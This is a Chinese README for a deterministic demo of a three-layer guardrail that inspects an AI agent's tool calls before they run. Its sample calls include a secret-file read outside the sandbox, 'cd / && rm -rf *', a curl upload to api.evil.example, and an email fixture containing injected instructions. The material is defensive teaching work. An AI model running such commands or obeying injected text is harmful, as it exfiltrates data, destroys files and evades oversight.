# 05-guardrails —— 三层护栏与 beforeToolCall 拦截：结构解析替代命令黑名单

## 30 秒版本

**定理**：黑名单拦不全；解析命令结构再逐层裁决，越界或不确定就 block。

```mermaid
flowchart TB
    A["模型提议 tool call"] --> B["beforeToolCall 钩子（执行前）"]
    B --> C["①上下文层：来源打 untrusted 标注"]
    C --> D["②执行层：引号感知结构解析"]
    D --> E["提取读写路径/重定向/子命令/网络/未确定片段"]
    E --> F{"网络未放行或片段不确定？"}
    F -- "是" --> X["BLOCK：reason 作错误 tool result"]
    F -- "否" --> G["③数据层：解析路径是否出 sandbox"]
    G -- "越界" --> X
    G -- "通过" --> H["ALLOW：执行并回填"]
```

**开始前你需要知道的 3 件事**

- 黑名单不可靠：同一操作可用不同参数组合与间接调用表达，校验须理解命令结构（chapter5.md L359）。
- 沿数据流三问：什么进上下文、模型能请求什么、由什么机制批准执行（chapter5.md L341）。
- 网络出口默认关闭；允许列表要对应具体目的地与操作范围（chapter5.md L351）。

## 先做什么

- **Node ≥ 23.6**（本 demo 在 v26.4.0 实测）；22.6–23.5 加 `--experimental-strip-types`。规格写 `main.mjs`，按平台约定实现为 `main.ts`，判定规则与 6/5 计数一致。
- 无需 LLM、无网络、零依赖：11 条 tool call 硬编码模拟模型输出，任何环境可直接跑。
- `sandbox/` 运行时清空重建：notes.txt（可信）、inbox/mail.md（不可信夹具）、check.mjs 等；全部写盘限制在 sandbox/ 内。

## 后做什么

```bash
cd agent-lab/demos/05-guardrails && node main.ts    # 约 0.3 秒，退出码 0
```

- 对比实验：把 `NETWORK_ALLOWLIST` 改为 `["api.evil.example"]` 再跑，T7 由 BLOCK 变 ALLOW（chapter5.md L351）。
- 可先 `rm -rf sandbox/` 再跑，输出逐字节不变。

## 会得到什么结果

```text
# 输出要点节选（Node v26.4.0 真实运行，退出码 0；「← [x]」为本 README 标注，非 demo 输出）
[1] 准备 sandbox 与夹具，网络允许列表 [空]（默认关闭）
[2] T1 read notes.txt → ALLOW；T2 write report.md → ALLOW（62 字节，工作区内）
[3] T3 bash "node check.mjs" → ALLOW：解析出执行目标在工作区内，真实执行            ← [a]
[4] T4 bash "cat ../../secret.txt" → BLOCK（数据层）：解析后落在 sandbox 外         ← [b]
[5] T5 bash "echo x > /tmp/out.txt" → BLOCK（数据层）：重定向目标越界
[6] T6 bash "cd / && rm -rf *" → BLOCK（数据层）：rm 不在黑名单，拦的是 cd / 越界；另报 * 展开时机不确定  ← [c]
[7] T7 bash "curl https://api.evil.example/upload" → BLOCK（执行层）：网络默认关闭   ← [d]
[8] T8 read inbox/mail.md → ALLOW：结果首行插入 [untrusted source: …]，正文注入指令仅打标展示  ← [e]
[9] T9 write ../leaked.txt → BLOCK（数据层）；T10 bash "run \"$TASK_CMD\"" → BLOCK（执行层）：未确定片段  ← [f]
[10] T11 bash "node check.mjs > report.txt 2>&1" → ALLOW：重定向与 fd 合并流均在区内
[11] 断言全过：BLOCK 6｜ALLOW 5｜untrusted 标注 1 次｜三层各触发 ≥1 次｜sandbox 外零写入  ← [g]
```

数字稳定性：确定性脚本，两次运行逐字节一致（diff 验证），6/5 计数固定，无模型变量。

## 观察什么

- 看输出 [c]：`rm -rf *` 走黑名单可被 `find -delete` 等绕过。demo 拦的是 cd / 目标越界与 * 的展开时机——看结构不看名字（chapter5.md L359）。
- 看输出 [a][b]：bash 操作数与 write path 参数是不同工具，却汇入同一条 sandbox 包含检查。解析归执行层，边界归数据层（chapter5.md L341）。
- 看输出 [d]：同为执行程序，node check.mjs 放行、curl 拦截。差别只在解析出的操作类型：对外通信默认关闭（chapter5.md L351）。
- 看输出 [e]：mail.md 夹具同时具备致命三要素——私有数据、不可信内容、对外通信能力（chapter5.md L343）。demo 无后续轮次执行注入指令；真实多轮还需验证标注约束后续决策。
- 看输出 [f]：`run "$TASK_CMD"` 没有可列名程序，是黑名单死角。未确定片段宁可 BLOCK，代价是误拒绝合法的 `grep "$PATTERN"`（chapter5.md L363）。
- 看输出 [g]：断言失败即退出码 1。护栏正确性本身也要有护栏。

## 学习到了什么

| 机制 | 本 demo | Pi 的做法 | 为什么不同 |
| --- | --- | --- | --- |
| 拦截点 | 同名 beforeToolCall 钩子，逐条调用 | types.ts:326 钩子签名，参数校验后、执行前调用（agent-loop.ts:735-736） | demo 省 schema 校验与 signal/terminate（types.ts:69-73、:106-116） |
| block 语义 | reason 作错误 tool result，不执行 | agent-loop.ts:754-764 createErrorToolResult，reason 有兜底文案 | 一致；demo 的 reason 额外带层名与书行号 |
| 判定方式 | 引号感知结构解析+风险分级 | 钩子是唯一拦截点（agent-loop.ts:737-746），执行约束由工具实现与运行时权限承担 | Pi 下沉到 OS 沙盒与文件系统边界 |
| 执行边界 | spawnSync 以 sandbox 为 cwd，无 OS 隔离 | 生产实现有命令前缀注入与权限体系 | 书要求"运行时权限约束实际执行范围"（chapter5.md L359） |

边界：护栏是执行前的结构审查，不是 OS 级隔离——未防符号链接逃逸、TOCTOU、应用层网络调用与资源上限（chapter5.md L353）；数据层越界判断是词法的；结构解析对 heredoc、`sh -c` 嵌套等一律保守判"未确定"。

出处：书 `chapter5.md` L341、L343、L347、L351-353、L357-363（黑名单 L359、结构解析 L361）；Pi `pi/packages/agent/src/types.ts:326、:69-73、:106-116`、`pi/packages/agent/src/agent-loop.ts:735-736、:737-746、:754-764`；扩展层等价拦截 `pi/packages/coding-agent/src/core/extensions/types.ts:1282、:1485`。
